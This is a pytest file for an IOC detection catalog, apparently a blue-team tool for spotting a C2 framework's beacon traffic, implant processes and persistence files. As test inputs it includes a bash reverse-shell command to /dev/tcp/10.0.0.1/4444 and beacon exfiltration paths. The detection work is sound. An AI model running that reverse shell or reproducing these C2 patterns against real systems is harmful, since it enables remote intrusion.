"""TDD for DET-001.3 - declarative IOC catalog."""

from __future__ import annotations

import re

import pytest

from lazyownbt.detection.events import (
    file_event,
    http_event,
    network_event,
    process_event,
)
from lazyownbt.detection.iocs import (
    GENERIC_IOCS,
    LAZYOWN_IOCS,
    OPERATORS,
    catalog_index,
    default_iocs,
    match_event,
    matches,
)


def _ids(event) -> set[str]:
    return {ioc.ioc_id for ioc in match_event(event)}


class TestLazyOwnWire:
    def test_checkin(self):
        event = http_event("POST", "/report/")
        assert "lazyown.beacon.checkin" in _ids(event)

    def test_malleable_checkin_still_ends_with_report(self):
        event = http_event("POST", "/gmail/v1/users/report/")
        assert "lazyown.beacon.checkin" in _ids(event)

    def test_hmac_header(self):
        event = http_event("POST", "/report/", headers={"X-Signature": "b" * 64})
        assert "lazyown.beacon.hmac" in _ids(event)

    def test_hmac_header_rejects_short_value(self):
        event = http_event("POST", "/report/", headers={"X-Signature": "abc"})
        assert "lazyown.beacon.hmac" not in _ids(event)

    def test_staging(self):
        assert "lazyown.beacon.stage" in _ids(http_event("GET", "/stage/beacon"))

    def test_log_exfil(self):
        assert "lazyown.beacon.exfil" in _ids(http_event("POST", "/log/YmVhY29uLWRhdGE="))

    def test_results_pull(self):
        assert "lazyown.beacon.results" in _ids(
            http_event("GET", "/api/beacon_results/lazyown_auto")
        )

    def test_dashboard_endpoints(self):
        assert "lazyown.c2.data_poll" in _ids(http_event("GET", "/api/data"))
        assert "lazyown.c2.gettasks" in _ids(http_event("GET", "/gettasks"))

    def test_default_c2_port(self):
        assert "lazyown.net.default_port" in _ids(network_event("127.0.0.1", 4444))

    def test_implant_process(self):
        event = process_event(
            "lazyown_beacon",
            pid=42,
            cmdline="/usr/bin/python3 beacon /tmp/.lazyown_beacon",
        )
        ids = _ids(event)
        assert "lazyown.proc.implant_name" in ids
        assert "lazyown.proc.tmp_implant" in ids

    def test_persistence_file(self):
        assert "lazyown.file.persistence" in _ids(file_event("/etc/systemd/system/lazyown.service"))

    def test_dropped_beacon_file(self):
        assert "lazyown.file.beacon" in _ids(file_event("/tmp/beacon.bin"))

    def test_benign_web_traffic_does_not_match_lazyown(self):
        event = http_event("GET", "/index.html", headers={"User-Agent": "Mozilla/5.0"})
        assert not any(ioc_id.startswith("lazyown.") for ioc_id in _ids(event))


class TestGeneric:
    def test_reverse_shell(self):
        event = process_event("bash", cmdline="bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")
        assert "generic.proc.reverse_shell" in _ids(event)

    def test_tmp_execution(self):
        assert "generic.proc.tmp_exec" in _ids(process_event("x", exe="/tmp/dropper"))

    def test_scanner_user_agent(self):
        event = http_event("GET", "/", headers={"User-Agent": "sqlmap/1.7"})
        assert "generic.http.scanner_ua" in _ids(event)


class TestCatalog:
    def test_ids_are_unique(self):
        ids = [ioc.ioc_id for ioc in default_iocs()]
        assert len(ids) == len(set(ids))

    def test_index(self):
        index = catalog_index()
        assert index["lazyown.beacon.checkin"] in LAZYOWN_IOCS

    def test_operators_valid(self):
        for ioc in default_iocs():
            assert ioc.operator in OPERATORS
            if ioc.operator == "regex":
                re.compile(ioc.pattern)
            assert 0.0 <= ioc.score <= 1.0

    def test_unknown_operator_raises(self):
        bad = GENERIC_IOCS[0].__class__(
            ioc_id="bad",
            description="bad",
            kind="http",
            field="uri",
            operator="telepathy",
            pattern="/x",
        )
        with pytest.raises(ValueError):
            matches(bad, http_event("GET", "/x"))

    def test_kind_mismatch_never_matches(self):
        ioc = LAZYOWN_IOCS[0]
        assert not matches(ioc, network_event("127.0.0.1", 4444))

    def test_to_dict_is_serializable(self):
        import json

        json.dumps([ioc.to_dict() for ioc in default_iocs()])
